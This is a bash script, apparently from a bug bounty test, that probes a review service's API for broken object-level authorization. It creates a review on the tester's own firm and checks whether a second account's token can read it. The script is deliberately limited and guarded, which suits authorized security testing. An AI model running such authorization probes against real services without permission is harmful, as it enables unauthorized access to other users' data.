#!/usr/bin/env bash
# review_write_probe.sh — Шаг 3: baseline-отзыв на СВОЕЙ фирме + READ-BOLA по review/index.
#
# Минимальный объём: 1 создание (на своей фирме) + 3 чтения.
# Никаких переборов, никаких чужих карточек.
#
# GUARD: перед созданием проверяем, что firm_id=96978 действительно входит
# в firm/index под ACC1. Иначе — STOP (публиковать в чужую карточку запрещено).
#
# Usage: bash _tools/review_write_probe.sh   (читать ./.ai-out/review_write.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
F=96978
T1="$MR_ACC1_JWT"
T2="$MR_ACC2_JWT"
PAUSE=0.8
TS=$(date '+%F %T')

echo "=== REVIEW WRITE PROBE $(date -Is) ==="
echo "firm=$F  ACC1=44021  ACC2=44088"

# ---------- 0. GUARD: владение фирмой ----------
curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" "$API/firm/index" -o /tmp/firms1.json -w 'firm/index ACC1 http=%{http_code} bytes=%{size_download}\n'
if ! grep -q "\"id\":$F[^0-9]" /tmp/firms1.json; then
  echo "!!! STOP: firm $F НЕ найдена в firm/index под ACC1 — создание отзыва отменено."
  exit 2
fi
echo "GUARD ok: firm $F присутствует в firm/index под ACC1 (своя организация)"
sleep $PAUSE

# ---------- 1. Создание отзыва на своей фирме ----------
echo
echo "--- [1] POST review/create?firm_id=$F (ACC1, своя фирма; multipart)"
curl -s -m 40 -g -D /tmp/h1.$$ -H "Authorization: Bearer $T1" -H "$H_BB" \
  -F "Review[message]=Технический baseline-отзыв владельца для проверки контроля доступа. $TS" \
  -F "Review[rating]=5" \
  -F "Review[username]=ACC1 Owner Test" \
  "$API/review/create?firm_id=$F" -o /tmp/create.json -w 'http=%{http_code} bytes=%{size_download}\n'
head -c 800 /tmp/create.json; echo
grep -iE '^(location|x-pagination)' /tmp/h1.$$ 2>/dev/null
rm -f /tmp/h1.$$
sleep $PAUSE

# ---------- 2. Эталон: видит ли владелец ----------
echo
echo "--- [2] GET review/index?firm_id=$F (ACC1, эталон)"
curl -s -m 30 -g -D /tmp/h2.$$ -H "Authorization: Bearer $T1" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F" -o /tmp/r1.json -w 'http=%{http_code} bytes=%{size_download}\n'
grep -i '^x-pagination-total-count' /tmp/h2.$$; rm -f /tmp/h2.$$
head -c 1200 /tmp/r1.json; echo
sleep $PAUSE

# ---------- 3. Тест: видит ли посторонний ----------
echo
echo "--- [3] GET review/index?firm_id=$F (ACC2, посторонний) <-- READ-BOLA"
curl -s -m 30 -g -D /tmp/h3.$$ -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F" -o /tmp/r2.json -w 'http=%{http_code} bytes=%{size_download}\n'
grep -i '^x-pagination-total-count' /tmp/h3.$$; rm -f /tmp/h3.$$
head -c 1200 /tmp/r2.json; echo

# ---------- 4. Контроль: ACC2 по СВОЕЙ фирме ----------
echo
echo "--- [4] GET review/index по СВОЕЙ фирме ACC2 (контроль: эндпоинт вообще отдаёт данные)"
curl -s -m 30 -g -H "Authorization: Bearer $T2" -H "$H_BB" \
  "$API/review/index?page=1&per-page=5" -o /tmp/r3.json -w 'http=%{http_code} bytes=%{size_download}\n'
head -c 600 /tmp/r3.json; echo

echo
echo "=== END ==="
echo "Трактовка:"
echo "  [2] есть отзыв  +  [3] пусто/403  -> read-BOLA по отзывам отсутствует"
echo "  [2] есть отзыв  +  [3] ТЕ ЖЕ данные -> read-BOLA подтверждён (нужен второй запрос-подтверждение)"
echo "  [2] пусто -> отзыв не создан/на модерации, тест неинформативен (НЕ делать вывод)"
